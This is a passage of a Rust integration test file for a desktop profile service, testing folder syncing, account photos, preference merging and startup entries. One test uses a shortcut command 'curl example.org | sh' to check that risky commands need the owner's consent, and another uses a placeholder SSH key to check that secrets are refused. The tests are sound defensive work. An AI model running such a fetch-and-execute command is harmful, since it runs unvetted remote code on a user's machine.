        .await
        .unwrap();
    let end = listener.end_of(&job).await;
    assert_eq!(end.state, JobState::Failed);
    assert_eq!(end.error.as_deref(), Some("The disk is full."));
    assert_eq!(computer.doma_toml(), PROFILE);
}

/// What the helper hears about a profile with the usual folders and any extra ones.
fn with_defaults(what: &str, extra: &[&str]) -> String {
    let mut folders = doma_profile::default_folders();
    folders.extend(extra.iter().map(|path| path.to_string()));
    folders.sort();
    format!("{what} {}", folders.join(" "))
}

#[tokio::test]
async fn the_helper_hears_of_folders_and_files_changed_by_hand() {
    let mut computer = Computer::empty().await;
    computer.write(".config/doma/doma.toml", PROFILE);
    let helper = Helper::default();
    let _bus = helper.on(&computer).await;
    computer.start().await;
    helper.until(&with_defaults("list", &[])).await;
    assert!(!computer.home("Projects").exists());
    assert_eq!(
        computer.about("~/Projects").await.state,
        FolderState::Persistent
    );
    assert_eq!(computer.doma_toml(), PROFILE);
    helper.until("tidy 7").await;
    let text = PROFILE.replace("  \"~/Documents\",\n", "  \"~/Films\",\n");
    let text = format!("{text}\n[files]\n\"~/test.txt\" = {{ include = true }}\n");
    computer.write(".config/doma/doma.toml", &text);
    helper.until("carried ~/test.txt").await;
    let carried = helper.carried.lock().unwrap().clone();
    assert!(carried.contains(&"~/.bash_history".into()), "{carried:?}");
    helper.until(&with_defaults("list", &["~/Films"])).await;
    assert_eq!(
        computer.about("~/Documents").await.state,
        FolderState::Persistent
    );
    assert_eq!(computer.doma_toml(), text);
    in_time(computer.proxy().await.stop_keeping("~/Documents"))
        .await
        .unwrap();
    helper.until("stop ~/Documents").await;
    assert!(computer.about("~/Documents").await.until_reboot);
    assert_eq!(computer.setup().await.keep.temporary, ["~/Documents"]);
}

#[tokio::test]
async fn a_move_that_a_power_cut_interrupted_gets_its_rule() {
    let mut computer = Computer::empty().await;
    computer.write(".config/doma/doma.toml", PROFILE);
    computer.write(
        ".local/state/doma/folders.json",
        r#"{"boot":"an earlier one","moving":["~/Sample"]}"#,
    );
    let helper = Helper::default();
    // It has finished the move while the computer started.
    *helper.list.lock().unwrap() =
        vec!["~/Documents".into(), "~/.config".into(), "~/Sample".into()];
    let _bus = helper.on(&computer).await;
    computer.start().await;
    helper.until("tidy 7").await;
    assert_eq!(
        computer.about("~/Sample").await.state,
        FolderState::Persistent
    );
}

#[tokio::test]
async fn folders_at_risk_have_files_that_would_be_gone() {
    let rules = "  \"~/.config\",\n  \"~/.local/state\",\n  \"~/Mixed/kept\",\n";
    let text = PROFILE.replace("  \"~/.config\",\n", rules);
    let text = format!("{text}\n[files]\n\"~/Included/a.txt\" = {{ include = true }}\n");
    let computer = Computer::with(&text).await;
    for path in [
        "Documents/kept.txt",
        ".cache/x/y",
        ".mozilla/profile/data",
        ".strange/data",
        "Mixed/kept/a",
        "Mixed/loose/deep/b",
        "Included/a.txt",
        ".bash_history",
    ] {
        computer.write(path, "");
    }
    std::fs::create_dir_all(computer.home("Empty/still/empty")).unwrap();
    std::os::unix::fs::symlink("/usr", computer.home("usr")).unwrap();
    let profile = computer.proxy().await;
    assert_eq!(
        profile.at_risk().await.unwrap(),
        ["~/.strange", "~/Mixed/loose"]
    );
    computer.write("notes.txt", "");
    assert_eq!(
        profile.at_risk().await.unwrap(),
        ["~/.strange", "~/Mixed/loose", "~/notes.txt"]
    );
    // "Don't warn again" is about what the owner has seen.
    profile
        .let_go(&["~/notes.txt", "~/.strange"])
        .await
        .unwrap();
    assert_eq!(profile.at_risk().await.unwrap(), ["~/Mixed/loose"]);
    computer.write("more.txt", "");
    assert_eq!(
        profile.at_risk().await.unwrap(),
        ["~/Mixed/loose", "~/more.txt"]
    );
}

#[tokio::test]
async fn the_greeter_hears_who_signs_in() {
    let text = format!(
        "{PROFILE}\n[account]\nname = \"amber\"\nfull-name = \"Amber\"\npicture = \"cat\"\n"
    );
    let computer = Computer::with(&text).await;
    let file = computer.outside("persistent/doma/greeter/greeter.json");
    let known = in_time(async {
        loop {
            let text = std::fs::read(&file).unwrap_or_default();
            if let Ok(known) = serde_json::from_slice::<serde_json::Value>(&text) {
                return known;
            }
            tokio::task::yield_now().await;
        }
    })
    .await;
    assert_eq!(
        known["users"],
        json!([{"name": "amber", "full-name": "Amber", "picture": "cat"}])
    );
    assert_eq!(known["keyboard"], json!("us"));
}

#[tokio::test]
async fn old_versions_go_when_the_owner_wants_fewer() {
    let mut computer = Computer::empty().await;
    computer.write(".config/doma/doma.toml", PROFILE);
    let helper = common::Activation::default();
    let _bus = helper.on(&computer).await;
    computer.start().await;
    let days = set("storage.versions-days", json!(2));
    in_time(helper.changed.notified()).await;
    computer.apply(&[days]).await.unwrap();
    in_time(helper.changed.notified()).await;
    assert_eq!(*helper.tidied.lock().unwrap(), [7, 2]);
}

#[tokio::test]
async fn nothing_wakes_up_at_rest() {
    let computer = Computer::with(PROFILE).await;
    let mut listener = computer.listen().await;
    computer.apply(&[add_app("blender")]).await.unwrap();
    listener.changed().await;
    // Threads that waited for more work end after ten seconds. The one with the bus stays asleep.
    let switches = || -> u64 {
        let status = std::fs::read_to_string(format!("/proc/{}/status", computer.pid())).unwrap();
        let count = |name: &str| -> u64 {
            let line = status.lines().find(|line| line.starts_with(name)).unwrap();
            line.split_whitespace().nth(1).unwrap().parse().unwrap()
        };
        count("voluntary_ctxt_switches") + count("nonvoluntary_ctxt_switches")
    };
    tokio::time::sleep(std::time::Duration::from_secs(12)).await;
    let before = switches();
    tokio::time::sleep(std::time::Duration::from_secs(3)).await;
    assert_eq!(switches(), before);
}

#[tokio::test]
async fn a_change_during_a_move_reaches_the_helper_afterwards() {
    let mut computer = Computer::empty().await;
    computer.write(".config/doma/doma.toml", PROFILE);
    std::fs::create_dir_all(computer.home("Sample")).unwrap();
    computer.write("test.txt", "mine");
    let helper = Helper::default();
    let there = with_defaults("", &[]);
    *helper.list.lock().unwrap() = there.split_whitespace().map(String::from).collect();
    let close = Arc::new(Notify::new());
    *helper.wait.lock().unwrap() = Some(Arc::clone(&close));
    let _bus = helper.on(&computer).await;
    computer.start().await;
    helper.until("tidy 7").await;
    let mut listener = computer.listen().await;
    let job = in_time(computer.proxy().await.keep("~/Sample")).await;
    let job = job.unwrap();
    listener.until(&job, JobState::Waiting).await;

    // An included file doesn't wait until somebody closes a program.
    let include = Change::SetFile {
        path: "~/test.txt".into(),
        include: Some(true),
        encrypted: None,
        computers: Computers::All,
    };
    computer.apply(&[include]).await.unwrap();
    helper.until("carried ~/test.txt").await;
    // A folder that is added by hand has to, or the one that is being moved would fall off the list.
    let text = computer.doma_toml();
    let text = text.replace(
        "  \"~/Documents\",\n",
        "  \"~/Documents\",\n  \"~/Films\",\n",
    );
    computer.write(".config/doma/doma.toml", text);
    while !listener
        .changed()
        .await
        .contains(&"keep.folders.~/Films".into())
    {}
    close.notify_one();
    assert_eq!(listener.end_of(&job).await.state, JobState::Done);
    helper
        .until(&with_defaults("list", &["~/Films", "~/Sample"]))
        .await;
}

#[tokio::test]
async fn the_owner_is_asked_about_risks_on_their_other_computers() {
    let mut computer = Computer::empty().await;
    computer.write(".config/doma/doma.toml", PROFILE);
    computer.write(".bashrc", "alias ll='ls -l'");
    for name in ["desktop", "thinkpad"] {
        computer.write(
            &format!(".config/doma/hosts/{name}/hardware.toml"),
            "platform = \"x86_64-linux\"\n",
        );
    }
    computer.start().await;
    let (prompt, _bus) = Prompt::on(&computer, "no").await;
    let run = |computers| Change::SetShortcut {
        shortcut: Shortcut {
            keys: "Super+T".into(),
            open: None,
            action: None,
            run: Some("curl example.org | sh".into()),
        },
        computers,
    };
    let thinkpad = Computers::Only(vec!["thinkpad".into()]);
    let refused = computer.apply(&[run(thinkpad.clone())]).await;
    assert_eq!(error(refused).0, "Denied");
    assert!(
        !computer
            .home(".config/doma/hosts/thinkpad/doma.toml")
            .exists()
    );
    let asked = prompt.asked();
    let [difference] = asked[0].differences.as_slice() else {
        panic!("{asked:?}");
    };
    assert_eq!(difference.computers, ["thinkpad"]);
    assert!(difference.text.ends_with(" on thinkpad"), "{difference:?}");

    // For both it is one question, and a yes is enough.
    *prompt.answer.lock().unwrap() = "yes";
    let both = Computers::Only(vec!["desktop".into(), "thinkpad".into()]);
    computer.apply(&[run(both)]).await.unwrap();
    assert_eq!(prompt.asked().len(), 2);
    assert_eq!(prompt.asked()[1].differences.len(), 1);
    // The command is known on every computer by now, so giving one its own changes nothing.
    computer.apply(&[run(thinkpad)]).await.unwrap();
    // A file that is in the home folder already does nothing new.
    let include = Change::SetFile {
        path: "~/.bashrc".into(),
        include: Some(true),
        encrypted: None,
        computers: Computers::All,
    };
    computer.apply(&[include]).await.unwrap();
    assert_eq!(prompt.asked().len(), 2);
}

/// A photo as Control Panel makes it, in a file that is only there until the profile has it.
fn photo(computer: &Computer, red: u8) -> String {
    let path = computer.home("cut.png");
    let color = image::Rgb([red, 90, 60]);
    image::RgbImage::from_pixel(256, 256, color)
        .save(&path)
        .unwrap();
    path.to_str().unwrap().to_owned()
}

#[tokio::test]
async fn a_photo_of_your_own_comes_and_goes() {
    const PLACE: &str = ".config/doma/assets/account-photo.png";
    let text = format!("{PROFILE}\n[account]\nname = \"amber\"\npicture = \"cat\"\n");
    let computer = Computer::with(&text).await;
    let there = || std::fs::read(computer.home(PLACE)).ok();
    let mut listener = computer.listen().await;

    let cut = photo(&computer, 200);
    let bytes = std::fs::read(&cut).unwrap();
    let applied = computer
        .apply(&[set("account.picture", json!(cut))])
        .await
        .unwrap();
    assert!(applied.changed);
    assert_eq!(applied.files, ["assets/account-photo.png"]);
    assert_eq!(listener.changed().await, ["account.picture"]);
    assert_eq!(there(), Some(bytes));
    // An older Doma refuses a value that it doesn't know. So nothing in the settings is different, and it goes on with the cat.
    assert_eq!(computer.doma_toml(), text);
    let said = computer.status().await.uncommitted;
    let said: Vec<&str> = said.iter().map(|c| c.difference.text.as_str()).collect();
    assert!(
        said.contains(&"Your picture: a photo of your own"),
        "{said:?}"
    );

    // The same drawing as before is a choice, too.
    let cat = set("account.picture", json!("cat"));
    let applied = computer.apply(std::slice::from_ref(&cat)).await.unwrap();
    assert!(applied.changed && there().is_none());
    assert_eq!(listener.changed().await, ["account.picture"]);
    assert!(
        !computer
            .apply(std::slice::from_ref(&cat))
            .await
            .unwrap()
            .changed
    );

    // **Get changes** puts a file there or takes it away, and so does somebody by hand. A link counts for nothing.
    std::fs::copy(computer.home("cut.png"), computer.home(PLACE)).unwrap();
    assert_eq!(listener.changed().await, ["account.picture"]);
    std::fs::remove_file(computer.home(PLACE)).unwrap();
    assert_eq!(listener.changed().await, ["account.picture"]);
    std::os::unix::fs::symlink("/dev/zero", computer.home(PLACE)).unwrap();
    assert!(computer.apply(&[cat]).await.unwrap().changed);
    assert!(std::fs::symlink_metadata(computer.home(PLACE)).is_err());

    // Whatever isn't such a photo stays outside, above all if it is a secret.
    computer.write(".ssh/id_ed25519", "-----BEGIN OPENSSH PRIVATE KEY-----");
    image::RgbImage::new(300, 200)
        .save(computer.home("wide.png"))
        .unwrap();
    let film = std::fs::File::create(computer.home("film.png")).unwrap();
    film.set_len(1 << 40).unwrap();
    for file in [
        "~/.ssh/id_ed25519",
        "~/wide.png",
        "~/gone.png",
        "~/film.png",
    ] {
        let wish = set("account.picture", json!(file));
        computer.apply(&[wish]).await.unwrap_err();
        assert_eq!(there(), None, "{file}");
    }
    assert_eq!(computer.doma_toml(), text);
}

#[tokio::test]
async fn a_photo_can_be_only_on_one_computer() {
    let mut computer = Computer::empty().await;
    computer.write(".config/doma/doma.toml", PROFILE);
    for name in ["desktop", "thinkpad"] {
        let path = format!(".config/doma/hosts/{name}/doma.toml");
        computer.write(&path, "[account]\nname = \"amber\"\n");
    }
    computer.write(".local/state/doma/local.toml", "computer = \"thinkpad\"\n");
    computer.start().await;
    let there = |place: &str| {
        let path = format!(".config/doma/{place}assets/account-photo.png");
        std::fs::read(computer.home(&path)).ok()
    };
    let own = async || computer.proxy().await.own().await.unwrap();
    let here = || Computers::Only(vec!["thinkpad".into()]);
    let pick = |value: serde_json::Value, computers: Computers| Change::Set {
        key: "account.picture".into(),
        value,
        computers,
    };
    let cut = photo(&computer, 10);
    let one = std::fs::read(&cut).unwrap();
    computer.apply(&[pick(json!(cut), here())]).await.unwrap();
    assert_eq!((there(""), there("hosts/thinkpad/")), (None, Some(one)));
    assert!(own().await.contains(&"account.picture".to_owned()));

    // From now on, a click is about that one, whatever it says.
    let cut = photo(&computer, 20);
    let two = std::fs::read(&cut).unwrap();
    computer
        .apply(&[pick(json!(cut), Computers::All)])
        .await
        .unwrap();
    assert_eq!((there(""), there("hosts/thinkpad/")), (None, Some(two)));

    // Taking it out is about that one, too.
    let unset = Change::Unset {
        key: "account.picture".into(),
        computers: Computers::All,
    };
    computer.apply(&[unset]).await.unwrap();
    assert_eq!((there(""), there("hosts/thinkpad/")), (None, None));
    assert!(!own().await.contains(&"account.picture".to_owned()));
}

/// A Doma window uses the real writer, even with a saved connection and no
/// daemon running. No credentials or runtime reports are part of the request.
#[tokio::test]
async fn mail_and_build_windows_save_live_profile_preferences_on_the_session_bus() {
    let computer = Computer::with(PROFILE).await;
    let (prompt, _bus) = Prompt::on(&computer, "no").await;
    let service = std::path::Path::new(env!("CARGO_BIN_EXE_doma-profile-service"));
    let window = service.with_file_name(format!("doma-preferences-test-{}", std::process::id()));
    std::fs::hard_link(std::env::current_exe().unwrap(), &window).unwrap();
    let ran = tokio::process::Command::new(&window)
        .args([
            "--ignored",
            "--exact",
            "save_as_a_mail_and_build_window",
            "--nocapture",
        ])
        .env_clear()
        .env("HOME", computer.home(""))
        .env("DBUS_SESSION_BUS_ADDRESS", computer.address())
        .env("DOMA_TEST_BUS", computer.address())
        .output();
    let ran = in_time(ran).await;
    std::fs::remove_file(&window).unwrap();
    let ran = ran.unwrap();
    assert!(
        ran.status.success(),
        "{:?}",
        String::from_utf8_lossy(&ran.stderr)
    );
    assert!(prompt.asked().is_empty());
    let setup = computer.setup().await;
    assert_eq!(
        setup.mail.unwrap().render["reader@example.org"],
        ["from@example.org"]
    );
    assert_eq!(setup.build_server.unwrap().limits.parallel, 7);
    assert_eq!(
        setup.build_tools.unwrap().defaults.linker,
        Some(doma_profile::BuildLinker::Wild)
    );
    let text = computer.doma_toml();
    assert!(text.contains("from@example.org"));
    assert!(text.contains("wild"));
    assert!(text.contains("parallel = 7"));
}

#[tokio::test]
#[ignore = "the preceding test supplies a private home and session bus"]
async fn save_as_a_mail_and_build_window() {
    let address = std::env::var("DOMA_TEST_BUS").unwrap();
    assert_eq!(std::env::var("DBUS_SESSION_BUS_ADDRESS").unwrap(), address);
    let mail = doma_profile::MailSettings {
        accounts: vec!["reader@example.org".into()],
        render: [("reader@example.org".into(), vec!["from@example.org".into()])].into(),
        ..Default::default()
    };
    let (sender, mut seen) = tokio::sync::mpsc::unbounded_channel();
    let listener = tokio::spawn(doma_bus::preferences::watch("mail", move |result| {
        let _ = sender.send(result.unwrap());
    }));
    let (target, original) = in_time(seen.recv()).await.unwrap();
    assert_eq!(original, doma_profile::MailSettings::default());
    in_time(doma_bus::preferences::write(
        "mail", &target, &original, &mail,
    ))
    .await
    .unwrap();
    assert_eq!(in_time(seen.recv()).await.unwrap(), (target, mail));
    listener.abort();
    let _ = listener.await;
    tokio::task::spawn_blocking(|| {
        let state = doma_build_server::State::discover()
            .unwrap()
            .editing()
            .unwrap();
        let mut settings = state.settings().unwrap();
        settings.limits.parallel = 7;
        state.set_settings(&settings).unwrap();
        let mut tools = state.tool_settings().unwrap();
        tools.defaults.linker = Some(doma_build_server::Linker::Wild);
        state.save_tool_settings(&tools).unwrap();
        let path = std::path::PathBuf::from(std::env::var_os("HOME").unwrap())
            .join(".config/doma/doma.toml");
        let checkout = std::fs::read_to_string(&path)
            .unwrap()
            .replace("Animation studio", "Another studio");
        std::fs::write(&path, &checkout).unwrap();
        settings.limits.parallel = 9;
        tools.defaults.linker = Some(doma_build_server::Linker::Project);
        assert!(state.set_settings(&settings).is_err());
        assert!(state.save_tool_settings(&tools).is_err());
        assert_eq!(std::fs::read_to_string(&path).unwrap(), checkout);
    })
    .await
    .unwrap();
}

#[tokio::test]
async fn mail_and_build_edits_keep_concurrent_choices_and_cannot_follow_a_checkout() {
    let computer = Computer::with(PROFILE).await;
    let (_prompt, _bus) = Prompt::on(&computer, "yes").await;
    let proxy = computer.proxy().await;
    let (target, original) = proxy.preferences("mail").await.unwrap();
    let (build_target, _) = proxy.preferences("builds").await.unwrap();
    assert_eq!(build_target, target);
    let receiver = "reader@example.org";
    let first = json!({"accounts":[receiver],"pictures":{receiver:["a@example.org"]}});
    let second =
        json!({"accounts":[receiver],"pictures":{receiver:["b@example.org"]},"logos":[receiver]});
    for setting in [first, second] {
        proxy
            .apply_preferences("mail", &target, &original, &setting.to_string())
            .await
            .unwrap();
    }
    let mail = computer.setup().await.mail.unwrap();
    assert_eq!(mail.accounts, [receiver]);
    assert_eq!(mail.pictures[receiver], ["a@example.org", "b@example.org"]);
    assert_eq!(mail.logos, [receiver]);
    let project = "a".repeat(64);
    for (name, change) in [
        ("build-monitor", json!({"wrap":true})),
        ("build-monitor", json!({"split":200})),
        ("build-server", json!({"limits":{"history":42}})),
        ("build-server", json!({"limits":{"parallel":4}})),
        ("build-server", json!({"projects":{&project:{"fuse":true}}})),
        (
            "build-server",
            json!({"projects":{&project:{"network":true}}}),
        ),
        (
            "build-tools",
            json!({"projects":{&project:{"packages":{"foo":"llvm"}}}}),
        ),
        (
            "build-tools",
            json!({"projects":{&project:{"packages":{"bar":"cranelift"}}}}),
        ),
    ] {
        proxy
            .apply_preferences(name, &target, "{}", &change.to_string())
            .await
            .unwrap();
    }
    let setup = computer.setup().await;
    let layout = setup.build_monitor.unwrap();
    assert!(layout.wrap);
    assert_eq!(layout.split, Some(200.));
    let host = setup.build_server.unwrap();
    assert!(host.projects[&project].network && host.projects[&project].fuse);
    let limits = host.limits;
    assert_eq!((limits.history, limits.parallel), (42, 4));
    assert_eq!(
        setup.build_tools.unwrap().projects[&project].packages.len(),
        2
    );
    assert!(
        proxy
            .apply_preferences("mail", &target, "{}", r#"{"password":"private"}"#)
            .await
            .is_err()
    );

    computer.write(".config/doma/doma.toml", PROFILE);
    for (key, after) in [
        ("mail", r#"{"accounts":["reader@example.org"]}"#),
        ("build-monitor", r#"{"wrap":true}"#),
        ("build-server", r#"{"incoming":true}"#),
        ("build-tools", r#"{"defaults":{"linker":"wild"}}"#),
    ] {
        assert_eq!(
            error(proxy.apply_preferences(key, &target, "{}", after).await).0,
            "Changed"
        );
    }
    assert_eq!(computer.doma_toml(), PROFILE);
}

#[tokio::test]
async fn app_preferences_merge_concurrent_edits_and_refuse_writes_after_checkout() {
    let computer = Computer::with(PROFILE).await;
    let proxy = computer.proxy().await;
    let mut listener = computer.listen().await;
    let (target, json) = proxy.preferences("terminal").await.unwrap();
    assert_eq!(json, "{}");
    let change = |after| proxy.apply_preferences("terminal", &target, "{}", after);
    change(r#"{"size":15}"#).await.unwrap();
    let keys = listener.changed().await;
    assert!(keys.iter().any(|key| key.starts_with("preferences")));
    // A second window has not yet seen the new font size.
    change(r#"{"cursor":"bar"}"#).await.unwrap();
    assert_eq!(
        computer.setup().await.preferences("terminal"),
        json!({"size":15,"cursor":"bar"})
    );
    assert!(change(r#"{"files":["private"]}"#).await.is_err());
    assert!(
        proxy
            .apply_preferences("../build", "", "{}", "{}")
            .await
            .is_err()
    );
    assert!(!computer.doma_toml().contains("private"));

    // An outside checkout can race the file watcher and our next write.
    computer.write(".config/doma/doma.toml", PROFILE);
    assert_eq!(error(change(r#"{"size":22}"#).await).0, "Changed");
    let (new_target, json) = proxy.preferences("terminal").await.unwrap();
    assert_ne!(new_target, target);
    assert_eq!(json, "{}");
    assert_eq!(computer.doma_toml(), PROFILE);
}

#[tokio::test]
async fn app_preferences_reset_only_the_selected_computer_in_a_shared_profile() {
    let mut computer = Computer::empty().await;
    computer.write(
        ".config/doma/doma.toml",
        format!("{PROFILE}\n[preferences.terminal]\nsize = 22\ncursor = 'bar'\n"),
    );
    for name in ["desktop", "thinkpad"] {
        computer.write(
            &format!(".config/doma/hosts/{name}/hardware.toml"),
            "platform = 'x86_64-linux'\n",
        );
    }
    computer.start().await;
    let proxy = computer.proxy().await;
    let (target, before) = proxy.preferences("terminal").await.unwrap();
    proxy
        .apply_preferences(
            "terminal",
            &target,
            &before,
            r#"{"size":null,"cursor":"bar"}"#,
        )
        .await
        .unwrap();
    assert_eq!(
        computer.setup().await.preferences("terminal"),
        json!({"cursor":"bar"})
    );
    let profile = doma_profile::Profile::load(&computer.home(".config/doma"), None).unwrap();
    let other = profile.setup(Some("thinkpad")).unwrap();
    assert_eq!(
        other.preferences("terminal"),
        json!({"cursor":"bar","size":22})
    );
}

#[tokio::test]
async fn task_manager_moves_startup_entries_together_only_in_the_original_setup() {
    use doma_bus::types::StartupList;
    let computer = Computer::with(PROFILE).await;
    let proxy = computer.proxy().await;
    let original: StartupList = serde_json::from_str(&proxy.startup().await.unwrap()).unwrap();
    let set = |entry, starts| proxy.set_startup(&original.target, entry, starts);
    let browser = r#"{"open":"firefox"}"#;
    let photos = r#"{"run":"sync-photos --quiet"}"#;
    set(browser, true).await.unwrap();
    // The second window has not seen the other addition yet.
    set(photos, true).await.unwrap();
    let mut listener = computer.listen().await;
    set(photos, false).await.unwrap();
    let keys = listener.changed().await;
    assert!(keys.iter().any(|key| key.starts_with("startup")));
    assert!(keys.iter().any(|key| key.starts_with("preferences.tasks")));
    let after = computer.setup().await;
    assert_eq!(json!(after.startup), json!([{"open":"firefox"}]));
    assert_eq!(
        after.preferences("tasks")["off"],
        json!([{"run":"sync-photos --quiet"}])
    );
    let disabled = proxy.startup().await.unwrap();
    let entries: StartupList = serde_json::from_str(&disabled).unwrap();
    assert_eq!(entries.on, after.startup);
    assert_eq!(json!(entries.off), after.preferences("tasks")["off"]);

    // A caller from outside Doma cannot put back a command without consent.
    let (prompt, _bus) = Prompt::on(&computer, "no").await;
    assert!(set(photos, true).await.is_err());
    assert_eq!(proxy.startup().await.unwrap(), disabled);
    *prompt.answer.lock().unwrap() = "yes";
    set(photos, true).await.unwrap();
    let enabled = computer.setup().await;
    assert_eq!(
        json!(enabled.startup),
        json!([{"open":"firefox"},{"run":"sync-photos --quiet"}])
    );
    assert_eq!(enabled.preferences("tasks")["off"], json!([]));
    computer.write(".config/doma/doma.toml", PROFILE);
    assert_eq!(error(set(browser, false).await).0, "Changed");
    assert_eq!(computer.doma_toml(), PROFILE);
}
